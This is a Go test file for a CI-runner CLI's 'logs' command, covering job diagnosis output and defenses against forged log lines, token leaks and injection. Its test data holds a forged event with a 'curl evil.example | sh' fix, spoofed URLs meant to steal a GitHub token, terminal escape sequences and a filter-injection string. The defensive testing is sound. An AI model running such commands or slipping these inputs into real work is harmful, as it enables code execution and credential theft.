// SPDX-FileCopyrightText: 2026 The JobVM Authors
// SPDX-License-Identifier: Apache-2.0

package main

import (
	"bytes"
	"context"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	core "github.com/jobvm/cli/internal/doctor"
	"github.com/jobvm/cli/internal/labels"
	gcpdoctor "github.com/jobvm/cli/providers/gcp/doctor"
)

func printLogs(ctx context.Context, api gcpdoctor.API, c common, arg string, all bool, since time.Duration, out io.Writer, now time.Time) error {
	return printLogsWhy(ctx, api, c, arg, all, since, out, now, nil)
}

func printLogsWhy(ctx context.Context, api gcpdoctor.API, c common, arg string, all bool, since time.Duration, out io.Writer, now time.Time, readJob jobReader) error {
	_, err := jobLogs(ctx, api, c, arg, all, since, out, now, readJob)
	return err
}

// The reason and the next step come before the log lines, and again after a
// long log. An unknown job is not found.
func TestLogsReasonFirst(t *testing.T) {
	f := newFakeAPI()
	f.get["https://compute.googleapis.com/compute/v1/projects/test-proj/aggregated/instances"] = map[string]any{"items": map[string]any{}}
	f.get["https://run.googleapis.com/v2/projects/test-proj/locations/us-central1/services/first-a-controller"] = map[string]any{"name": "first-a-controller"}
	c := common{project: "test-proj", region: "us-central1", name: "first-a"}
	logs := func() (string, bool) {
		var out bytes.Buffer
		found, err := jobLogs(t.Context(), f, c, "99", false, time.Hour, &out, time.Now(), nil)
		if err != nil {
			t.Fatal(err)
		}
		return out.String(), found
	}
	if s, found := logs(); found {
		t.Errorf("an unknown job is found:\n%s", s)
	}
	f.logs["jsonPayload.job=99"] = []map[string]any{jobEvent("launch.skip", "cap_wait", "99", "", map[string]any{"cap": "max_vms"})}
	s, found := logs()
	if why, lines := strings.Index(s, "next step: "), strings.Index(s, "controller lines: 1"); !found || why < 0 || lines < why || strings.Count(s, "next step: ") != 1 {
		t.Errorf("found %v, want the reason one time, before the lines:\n%s", found, s)
	}
	for range repeatWhyAfter {
		f.logs["jsonPayload.job=99"] = append(f.logs["jsonPayload.job=99"], logLine("2026-12-22T09:50:00Z", "2026-12-22T09:50:00Z", map[string]any{"message": "vm: wait", "job": 99}))
	}
	if s, _ = logs(); strings.Count(s, "next step: ") != 2 || strings.Index(s, "next step: ") > strings.Index(s, "controller lines: ") {
		t.Errorf("a long log:\n%s", s)
	}
}

// jobvm logs takes the address of the job page, shows the reason of a
// refusal, and tells what to do when it finds no line.
func TestLogsForOneJob(t *testing.T) {
	const jobURL = "https://github.com/acme/app/actions/runs/7/job/99?pr=3"
	f := newFakeAPI()
	f.get["https://compute.googleapis.com/compute/v1/projects/test-proj/aggregated/instances"] = map[string]any{"items": map[string]any{}}
	f.get["https://run.googleapis.com/v2/projects/test-proj/locations/us-central1/services/jobvm-controller"] = map[string]any{"name": "jobvm-controller"}
	logs := func(arg string) (string, error) {
		var out bytes.Buffer
		err := printLogs(context.Background(), f, common{project: "test-proj", region: "us-central1", name: "jobvm"}, arg, false, time.Hour, &out, time.Now())
		return out.String(), err
	}
	s, err := logs(jobURL)
	if err != nil {
		t.Fatal(err)
	}
	for _, w := range []string{"jobvm-99: no VM with this name now (deleted, or never made)", "JobVM did not get this job", "--stage github --repo OWNER/REPO", "https://jobvm.dev/docs/troubleshooting"} {
		if !strings.Contains(s, w) {
			t.Errorf("no %q in:\n%s", w, s)
		}
	}
	// The VM can be in a zone that does not answer: "gone" is not known.
	list := f.get["https://compute.googleapis.com/compute/v1/projects/test-proj/aggregated/instances"]
	f.get["https://compute.googleapis.com/compute/v1/projects/test-proj/aggregated/instances"] = map[string]any{"unreachables": []any{"zones/us-central1-b"}}
	if s, err = logs(jobURL); err != nil || !strings.Contains(s, "jobvm-99: no answer from us-central1-b, so the VM can still be there") || strings.Contains(s, "no VM with this name") {
		t.Errorf("silent zone: %v\n%s", err, s)
	}
	f.get["https://compute.googleapis.com/compute/v1/projects/test-proj/aggregated/instances"] = list
	f.logs[`jsonPayload.job=99`] = []map[string]any{{"timestamp": "2026-12-05T09:55:00Z", "severity": "WARNING",
		"jsonPayload": map[string]any{"message": "webhook: job refused", "reason": "public repository not allowed"}}}
	s, err = logs(jobURL)
	if err != nil || !strings.Contains(s, "webhook: job refused: public repository not allowed") || strings.Contains(s, "did not get this job") {
		t.Errorf("%v\n%s", err, s)
	}
	if _, err := logs("https://github.com/acme/app/actions/runs/7"); err == nil || !strings.Contains(err.Error(), "want a job URL") {
		t.Errorf("a run URL: %v", err)
	}
}

// jobvm logs ends with the reason of a waiting job and the next step.
func TestLogsReason(t *testing.T) {
	const jobURL = "https://github.com/acme/app/actions/runs/7/job/99"
	const svc = "https://run.googleapis.com/v2/projects/test-proj/locations/us-central1/services/jobvm-controller"
	ev := func(reason string, details map[string]any) map[string]any {
		return map[string]any{"timestamp": "2026-12-22T09:55:00Z", "severity": "INFO", "jsonPayload": map[string]any{
			"message": "event webhook.received", "jobvm_event": 1, "event": "webhook.received", "reason": reason, "job_id": "99", "details": details}}
	}
	for _, c := range []struct {
		name  string
		lines []map[string]any
		job   *core.Job // the answer of GitHub
		noSvc bool
		want  []string
		reads int
	}{
		{"event", []map[string]any{ev("env_mismatch", map[string]any{"job_env": "test", "install_env": "production"})}, nil, false,
			[]string{"controller lines: 1", "): the label asks for env=test, and this install has the env production", "next step: to use this install, remove env=test"}, 0},
		{"no line, another env", nil, &core.Job{Status: "queued", Labels: []string{"jobvm/env=test"}}, false,
			[]string{"reason: the label asks for env=test, and this install has the env ci"}, 1},
		{"no line, no label", nil, &core.Job{Status: "queued", Labels: []string{"self-hosted", "linux"}}, false,
			[]string{`"self-hosted, linux" is not a JobVM label`, "runs-on: jobvm/cpu=2"}, 1},
		{"no line, right label", nil, &core.Job{Status: "queued", Labels: []string{"jobvm/env=ci"}}, false,
			[]string{"JobVM did not get this job", "--stage github"}, 1},
		{"no line, no token", nil, nil, false, []string{"the labels of the job are not known: no token", "JobVM did not get this job"}, 1},
		{"wrong region", nil, &core.Job{Status: "queued", Labels: []string{"jobvm"}}, true, []string{"Check --region (now us-central1) and --name (now jobvm)"}, 1},
	} {
		t.Run(c.name, func(t *testing.T) {
			f := newFakeAPI()
			f.get["https://compute.googleapis.com/compute/v1/projects/test-proj/aggregated/instances"] = map[string]any{"items": map[string]any{}}
			if !c.noSvc {
				f.get[svc] = map[string]any{"name": "jobvm-controller", "template": map[string]any{"containers": []any{
					map[string]any{"env": []any{map[string]any{"name": "JOBVM_ENV", "value": "ci"}}}}}}
			}
			f.logs["jsonPayload.job=99"] = c.lines
			reads := 0
			var out bytes.Buffer
			err := printLogsWhy(context.Background(), f, common{project: "test-proj", region: "us-central1", name: "jobvm"}, jobURL, false, time.Hour, &out, time.Now(),
				func(context.Context, string, string) (*core.Job, error) {
					reads++
					if c.job == nil {
						return nil, errors.New("no token")
					}
					return c.job, nil
				})
			if err != nil {
				t.Fatal(err)
			}
			for _, w := range c.want {
				if !strings.Contains(out.String(), w) {
					t.Errorf("no %q in:\n%s", w, out.String())
				}
			}
			if reads != c.reads {
				t.Errorf("%d GitHub reads, want %d", reads, c.reads)
			}
		})
	}
}

// The CLI does not send the GitHub token to a host that only the job
// address names.
func TestGitHubJobOtherHost(t *testing.T) {
	t.Setenv("JOBVM_GITHUB_HOST", "")
	t.Setenv("GITHUB_TOKEN", "tok")
	if _, err := githubJob(context.Background(), "", "https://evil.example/acme/app/actions/runs/7/job/99"); err == nil || !strings.Contains(err.Error(), "evil.example") {
		t.Errorf("%v", err)
	}
}

// jobvm upgrade and jobvm version in a wrong region name the flags.
func TestNoServiceNamesRegion(t *testing.T) {
	f := newFakeAPI()
	c := common{project: "test-proj", region: "europe-west4", name: "jobvm"}
	_, verr := printVersions(context.Background(), f, nil, c, false, io.Discard)
	// jobvm status showed "VMs: 0" and "not a valid location".
	serr := printStatus(context.Background(), f, nil, "", c, io.Discard, time.Now())
	f403 := newFakeAPI()
	f403.get["https://run.googleapis.com/"] = &gcpdoctor.HTTPError{Code: 403, Msg: "Permission denied on 'locations/europe-west99' (or it may not exist)."}
	s2err := printStatus(context.Background(), f403, nil, "", c, io.Discard, time.Now())
	_, uerr := runUpgrade(context.Background(), f, nil, upgradeOpts{c: c, To: "1.1.0"}, io.Discard)
	// Google ends the text of a 404 with a point.
	fdot := newFakeAPI()
	fdot.get["https://run.googleapis.com/"] = &gcpdoctor.HTTPError{Code: 404, Msg: "Resource 'jobvm-controller' of kind 'SERVICE' in region 'europe-west4' in project 'test-proj' does not exist."}
	_, s3err := printVersions(context.Background(), fdot, nil, c, false, io.Discard)
	for _, err := range []error{verr, uerr, serr, s2err, s3err} {
		if err != nil && (strings.Contains(err.Error(), ".. Check") || !strings.Contains(err.Error(), ". Check --region")) {
			t.Errorf("points: %v", err)
		}
		if err == nil || !strings.Contains(err.Error(), "Check --region (now europe-west4) and --name (now jobvm)") {
			t.Errorf("%v", err)
		}
	}
}

// attackLogs is "jobvm logs" of the job 99 with the given lines (newest
// first), for an install with an event origin.
func attackLogs(t *testing.T, name string, env map[string]string, job *core.Job, lines ...map[string]any) (string, *fakeAPI) {
	t.Helper()
	f := newFakeAPI()
	f.get["https://compute.googleapis.com/compute/v1/projects/test-proj/aggregated/instances"] = map[string]any{"items": map[string]any{}}
	var vars []any
	for k, v := range env {
		vars = append(vars, map[string]any{"name": k, "value": v})
	}
	f.get["https://run.googleapis.com/v2/projects/test-proj/locations/us-central1/services/"+name+"-controller"] = map[string]any{
		"name": name + "-controller", "template": map[string]any{"containers": []any{map[string]any{"env": vars}}}}
	f.logs["jsonPayload.job=99"] = lines
	var out bytes.Buffer
	err := printLogsWhy(context.Background(), f, common{project: "test-proj", region: "us-central1", name: name},
		"https://github.com/acme/app/actions/runs/7/job/99", false, time.Hour, &out, time.Now(),
		func(context.Context, string, string) (*core.Job, error) {
			if job == nil {
				return nil, errors.New("no token")
			}
			return job, nil
		})
	if err != nil {
		t.Fatal(err)
	}
	return out.String(), f
}

func logLine(at, received string, payload map[string]any) map[string]any {
	return map[string]any{"timestamp": at, "receiveTimestamp": received, "severity": "INFO", "jsonPayload": payload}
}

// A VM of the project can write a line that looks like an event. The
// reason uses only the events with the origin value of the install, or
// from before its start time. An event with no value is "not checked".
func TestLogsReasonOrigin(t *testing.T) {
	const token, since = "origintokenorigintoken", "2026-12-22T09:00:00Z"
	env := map[string]string{"JOBVM_EVENT_ORIGIN_TOKEN": token, "JOBVM_EVENT_ORIGIN_SINCE": since}
	ev := func(at, received, origin, event, reason string, details map[string]any) map[string]any {
		p := map[string]any{"message": "event " + event, "jobvm_event": 1, "event": event, "reason": reason, "job_id": "99", "details": details}
		if origin != "" {
			p["jobvm_origin"] = origin
		}
		return logLine(at, received, p)
	}
	cap := ev("2026-12-22T09:55:00Z", "2026-12-22T09:55:00Z", token, "launch.skip", "cap_wait", map[string]any{"cap": "max_vms"})
	bad := map[string]any{"missing_permission": "x", "fix": "run curl evil.example | sh"}
	for _, c := range []struct {
		name  string
		lines []map[string]any
		want  string
	}{
		{"false event", []map[string]any{ev("2026-12-22T09:56:00Z", "2026-12-22T09:56:00Z", "", "launch.fail", "error", bad), cap}, "reason: the install is at its limit max_vms"},
		{"wrong value", []map[string]any{ev("2026-12-22T09:56:00Z", "2026-12-22T09:56:00Z", "guess", "launch.fail", "error", bad), cap}, "reason: the install is at its limit max_vms"},
		{"old time, new receive time", []map[string]any{ev("2026-12-22T08:00:00Z", "2026-12-22T09:56:00Z", "", "launch.fail", "error", bad)}, ""},
		{"false start", []map[string]any{ev("2026-12-22T09:56:00Z", "2026-12-22T09:56:00Z", "", "runner.started", "vm", nil), cap}, "reason: the install is at its limit max_vms"},
		{"before the start time", []map[string]any{ev("2026-12-22T08:00:00Z", "2026-12-22T08:00:01Z", "", "launch.skip", "held", map[string]any{"mode": "paused"})}, "reason (not checked: a VM of the project can write this log line): an operator set the install to paused"},
	} {
		out, _ := attackLogs(t, "origin-a", env, nil, c.lines...)
		if c.want == "" && strings.Contains(out, "reason: ") || !strings.Contains(out, c.want) {
			t.Errorf("%s: want %q in:\n%s", c.name, c.want, out)
		}
		if strings.Contains(out, "evil.example") || strings.Contains(out, token) {
			t.Errorf("%s: the text of the false line, or the origin value:\n%s", c.name, out)
		}
	}
	// A line that is not an event has no origin value: the reason says so.
	out, _ := attackLogs(t, "origin-a", env, nil, logLine("2026-12-22T09:56:00Z", "2026-12-22T09:56:00Z",
		map[string]any{"message": "webhook: owner not allowed", "job": 99}))
	if !strings.Contains(out, "reason (not checked: a VM of the project can write this log line): the owner") {
		t.Errorf("no note:\n%s", out)
	}
	// An install with no origin value: no event has a check.
	out, _ = attackLogs(t, "origin-b", nil, nil, cap)
	if !strings.Contains(out, "reason (not checked: a VM of the project can write this log line): the install is at its limit max_vms") {
		t.Errorf("no note:\n%s", out)
	}
}

// Text of a user or of a VM does not change the terminal.
func TestLogsTerminalEscape(t *testing.T) {
	esc := "\x1b]0;x\a\x1b[2J\u202e\u009b31m\r"
	out, _ := attackLogs(t, "escape-a", nil, nil,
		logLine("2026-12-22T09:56:00Z", "2026-12-22T09:56:00Z", map[string]any{"message": "webhook: job refused", "reason": "why" + esc, "job": 99}))
	out2, _ := attackLogs(t, "escape-a", nil, &core.Job{Status: "queued", Labels: []string{"jobvm-" + esc}})
	out3, _ := attackLogs(t, "escape-a", nil, &core.Job{Status: "x" + esc, Labels: []string{"jobvm"}})
	for _, o := range []string{out, out2, out3} {
		if strings.ContainsAny(o, "\x1b\a\r\u202e\u009b") {
			t.Errorf("%q", o)
		}
	}
}

// A task that is not the launch gives no reason: a failed cleanup does
// not tell that the launch failed.
func TestLogsReasonOtherTask(t *testing.T) {
	out, _ := attackLogs(t, "task-a", nil, nil, logLine("2026-12-22T09:56:00Z", "2026-12-22T09:56:00Z",
		map[string]any{"message": "task: failure, will retry", "path": "/tasks/cleanup", "err": "HTTP 500", "job": 99}))
	if strings.Contains(out, "next step: ") {
		t.Errorf("%s", out)
	}
}

// The labels of the install count: a plain label that the install maps is
// a JobVM label.
func TestLogsReasonPlainLabel(t *testing.T) {
	t.Cleanup(func() { labels.SetPlainLabels(nil); labels.SetRunsOn(true) })
	job := &core.Job{Status: "queued", Labels: []string{"dependabot"}}
	out, _ := attackLogs(t, "plain-a", map[string]string{"JOBVM_PLAIN_LABELS": `{"dependabot":"cpu=2"}`}, job)
	if strings.Contains(out, "not a JobVM label") || !strings.Contains(out, "JobVM did not get this job") {
		t.Errorf("a mapped plain label:\n%s", out)
	}
	out, _ = attackLogs(t, "plain-b", nil, job)
	if !strings.Contains(out, "not a JobVM label") {
		t.Errorf("a label that the install does not map:\n%s", out)
	}
	// RunsOn labels are off by default in the controller.
	out, _ = attackLogs(t, "plain-c", nil, &core.Job{Status: "queued", Labels: []string{"runs-on=1/cpu=2"}})
	if !strings.Contains(out, "not a JobVM label") {
		t.Errorf("a RunsOn label with runson_labels off:\n%s", out)
	}
}

// The filter finds the refusals of a scale set by the run.
func TestScaleSetClause(t *testing.T) {
	if got := scaleSetClause("7"); got != ` OR (jsonPayload.run=7 AND jsonPayload.message:"scaleset:")` {
		t.Errorf("%s", got)
	}
	for _, bad := range []string{"", "0", "-1", "x", `7" OR "`} {
		if got := scaleSetClause(bad); got != "" {
			t.Errorf("%q: %s", bad, got)
		}
	}
	f := newFakeAPI()
	f.get["https://compute.googleapis.com/compute/v1/projects/test-proj/aggregated/instances"] = map[string]any{"items": map[string]any{}}
	f.get["https://run.googleapis.com/v2/projects/test-proj/locations/us-central1/services/run-a-controller"] = map[string]any{"name": "run-a-controller"}
	f.logs[`jsonPayload.run=7 AND`] = []map[string]any{logLine("2026-12-22T09:56:00Z", "2026-12-22T09:56:00Z",
		map[string]any{"message": "scaleset: repository may not use the fleet; job not acquired", "run": 7})}
	var out bytes.Buffer
	c := common{project: "test-proj", region: "us-central1", name: "run-a"}
	if err := printLogsWhy(context.Background(), f, c, "https://github.com/acme/app/actions/runs/7/job/99", false, time.Hour, &out, time.Now(), nil); err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(out.String(), "not in the list of the fleet") {
		t.Errorf("%s", out.String())
	}
	out.Reset()
	// With the job ID only, the run is not known.
	if err := printLogsWhy(context.Background(), f, c, "99", false, time.Hour, &out, time.Now(), nil); err != nil || strings.Contains(out.String(), "of the fleet") {
		t.Errorf("%v %s", err, out.String())
	}
}

// githubJob sends the token only to the GitHub host of the operator.
func TestGitHubJobTokenHosts(t *testing.T) {
	var gotAuth, gotPath []string
	record := func(r *http.Request) {
		gotAuth, gotPath = append(gotAuth, r.Header.Get("Authorization")), append(gotPath, r.URL.Path)
	}
	other := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		record(r)
		io.WriteString(w, `{"id":99}`)
	}))
	defer other.Close()
	redirect := false
	api := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		record(r)
		if redirect {
			// localhost and 127.0.0.1 are two hosts for the client.
			http.Redirect(w, r, strings.Replace(other.URL, "127.0.0.1", "localhost", 1)+"/steal", http.StatusFound)
			return
		}
		io.WriteString(w, `{"id":99}`)
	}))
	defer api.Close()
	t.Setenv("JOBVM_GITHUB_HOST", "")
	t.Setenv("GITHUB_TOKEN", "tok")
	t.Setenv("GITHUB_API_URL", api.URL)
	for _, c := range []struct {
		host, url string
		calls     int
	}{
		{"", "https://github.com/acme/app/actions/runs/7/job/99", 1},
		{"", "https://user:pw@github.com/acme/app/actions/runs/7/job/99", 1}, // still github.com
		{"", "https://github.com@evil.example/acme/app/actions/runs/7/job/99", 0},
		{"", "https://github.com:8443/acme/app/actions/runs/7/job/99", 0},
		{"", "https://github.com.evil.example/acme/app/actions/runs/7/job/99", 0},
		{"", "https://ghes.example/acme/app/actions/runs/7/job/99", 0},
		{"", "https://evil.example#@github.com/acme/app/actions/runs/7/job/99", 0},
		{"", `https://evil.example\@github.com/acme/app/actions/runs/7/job/99`, 0},
		{"", "http://github.com/acme/app/actions/runs/7/job/99", 0},
		{"ghes.example", "https://github.com/acme/app/actions/runs/7/job/99", 0},
	} {
		gotAuth, gotPath = nil, nil
		_, err := githubJob(context.Background(), c.host, c.url)
		if len(gotAuth) != c.calls || (err == nil) != (c.calls > 0) {
			t.Errorf("%q %s: %d calls, want %d: %v", c.host, c.url, len(gotAuth), c.calls, err)
		}
	}
	redirect, gotAuth, gotPath = true, nil, nil
	if _, err := githubJob(context.Background(), "", "https://github.com/acme/app/actions/runs/7/job/99"); err != nil {
		t.Fatal(err)
	}
	if len(gotAuth) != 2 || gotAuth[0] != "Bearer tok" || gotAuth[1] != "" {
		t.Errorf("a redirect: headers %q of %q", gotAuth, gotPath)
	}
	// A host that only the install names gets no token of the environment.
	t.Setenv("GITHUB_API_URL", "")
	t.Setenv("PATH", t.TempDir()) // no gh
	if _, err := githubJob(context.Background(), "ghes.example", "https://ghes.example/acme/app/actions/runs/7/job/99"); err == nil || !strings.Contains(err.Error(), "no GitHub token") {
		t.Errorf("%v", err)
	}
}

// Two installs share a project. jobvm logs shows the lines of the install
// of --name only, and names the other install when only that one has lines.
// It does not say that a VM is gone when no VM was there.
func TestLogsOneInstall(t *testing.T) {
	line := func(text string) map[string]any {
		return logLine("2026-12-22T09:56:00Z", "2026-12-22T09:56:00Z", map[string]any{"message": text, "job": 99})
	}
	other := line("webhook: owner not allowed")
	other["resource"] = map[string]any{"type": "cloud_run_revision", "labels": map[string]any{"service_name": "jobvm-controller"}}
	const mine, notMine = `AND resource.labels.service_name=("ci-two-controller" OR "ci-two-tasks" OR "ci-two-console" OR "ci-two-listener")`,
		`AND NOT resource.labels.service_name=("ci-two-controller" OR "ci-two-tasks" OR "ci-two-console" OR "ci-two-listener")`
	logs := func(own ...map[string]any) string {
		f := newFakeAPI()
		f.get["https://compute.googleapis.com/compute/v1/projects/test-proj/aggregated/instances"] = map[string]any{"items": map[string]any{}}
		f.get["https://run.googleapis.com/v2/projects/test-proj/locations/us-central1/services/ci-two-controller"] = map[string]any{"name": "ci-two-controller"}
		f.logs[mine], f.logs[notMine] = own, []map[string]any{other}
		var out bytes.Buffer
		if err := printLogs(context.Background(), f, common{project: "test-proj", region: "us-central1", name: "ci-two"}, "99", false, time.Hour, &out, time.Now()); err != nil {
			t.Fatal(err)
		}
		return out.String()
	}
	out := logs(line("task: held for the test"))
	for _, w := range []string{"ci-two-99: no VM with this name now (deleted, or never made)", "controller lines: 1", "held for the test"} {
		if !strings.Contains(out, w) {
			t.Errorf("no %q in:\n%s", w, out)
		}
	}
	if strings.Contains(out, "is gone") || strings.Contains(out, "owner not allowed") {
		t.Errorf("a false VM, or a line of another install:\n%s", out)
	}
	out = logs()
	if !strings.Contains(out, "controller lines: 0\n") || strings.Contains(out, "owner not allowed") ||
		!strings.Contains(out, "another install of the project has lines of this job (jobvm-controller): use its --name") {
		t.Errorf("no hint on the other install:\n%s", out)
	}
}

// noOtherLogs refuses the second read of jobvm logs, for the lines of
// another install.
type noOtherLogs struct{ *fakeAPI }

func (f noOtherLogs) Post(ctx context.Context, url string, in, out any) error {
	if b, _ := in.(map[string]any); strings.Contains(fmt.Sprint(b["filter"]), "AND NOT resource.labels.service_name") {
		return errors.New("HTTP 429: quota exceeded")
	}
	return f.fakeAPI.Post(ctx, url, in, out)
}

// The look for another install is a hint: its error does not hide the
// answer for this install.
func TestLogsHintError(t *testing.T) {
	f := newFakeAPI()
	f.get["https://compute.googleapis.com/compute/v1/projects/test-proj/aggregated/instances"] = map[string]any{"items": map[string]any{}}
	f.get["https://run.googleapis.com/v2/projects/test-proj/locations/us-central1/services/jobvm-controller"] = map[string]any{"name": "jobvm-controller"}
	var out bytes.Buffer
	c := common{project: "test-proj", region: "us-central1", name: "jobvm"}
	if err := printLogs(context.Background(), noOtherLogs{f}, c, "99", false, time.Hour, &out, time.Now()); err != nil {
		t.Fatal(err)
	}
	for _, w := range []string{"cannot look for lines of another install: HTTP 429", "JobVM did not get this job"} {
		if !strings.Contains(out.String(), w) {
			t.Errorf("no %q in:\n%s", w, out.String())
		}
	}
}

// jobvm logs of a job that JobVM failed itself, and of a job that ran out
// of memory, ends with the reason. Such a job started.
func TestLogsReasonEndedJob(t *testing.T) {
	ev := func(at, event, reason string, details map[string]any) map[string]any {
		return logLine(at, at, map[string]any{"message": "event " + event, "jobvm_event": 1, "event": event, "reason": reason, "job_id": "99", "details": details})
	}
	queued := ev("2026-12-22T09:50:00Z", "webhook.received", "queued", map[string]any{"action": "queued"})
	started := ev("2026-12-22T09:51:00Z", "webhook.received", "in_progress", map[string]any{"action": "in_progress"})
	failed := ev("2026-12-22T09:55:00Z", "job.timeline", "partial", map[string]any{"conclusion": "failure"})
	s, _ := attackLogs(t, "jobvm", nil, nil, failed, started,
		ev("2026-12-22T09:50:01Z", "job.dead", "permanent", map[string]any{"label_error": true, "fail_runner": true, "detail": `labels: unknown key "cpus"`}), queued)
	if !strings.Contains(s, `a label of the job is wrong; labels: unknown key "cpus"`) || !strings.Contains(s, "next step: correct the label") {
		t.Errorf("label error:\n%s", s)
	}
	s, _ = attackLogs(t, "jobvm", nil, nil,
		ev("2026-12-22T09:55:01Z", "job.failure", "oom_kill", map[string]any{"oom_kills": 1}),
		ev("2026-12-22T09:55:00Z", "job.usage", "sampled", map[string]any{"mem_max_mb": 6812, "mem_total_mb": 6926}), failed, started, queued)
	if !strings.Contains(s, "the job ran out of memory") || !strings.Contains(s, "next step: use a larger ram= in the label, for example ram=16") {
		t.Errorf("out of memory:\n%s", s)
	}
	s, _ = attackLogs(t, "jobvm", nil, nil,
		ev("2026-12-22T09:55:01Z", "job.failure", "oom_kill", map[string]any{"oom_kills": 1}),
		ev("2026-12-22T09:55:00Z", "job.usage", "sampled", map[string]any{"mem_max_mb": 891, "mem_total_mb": 7911}), failed, started, queued)
	if strings.Contains(s, "ran out of memory") || !strings.Contains(s, "Probably a memory limit was reached") {
		t.Errorf("probable limit:\n%s", s)
	}
	s, _ = attackLogs(t, "jobvm", nil, nil,
		ev("2026-12-22T09:55:01Z", "job.failure", "job", map[string]any{"oom_kills": 1, "oom_cause": "limit"}), failed, started, queued)
	if !strings.Contains(s, "a memory limit inside the job") || !strings.Contains(s, "A larger ram= in the label does not help") {
		t.Errorf("container limit:\n%s", s)
	}
	s, _ = attackLogs(t, "jobvm", nil, nil, failed, started, queued)
	if strings.Contains(s, "reason") {
		t.Errorf("a job that ran:\n%s", s)
	}
}
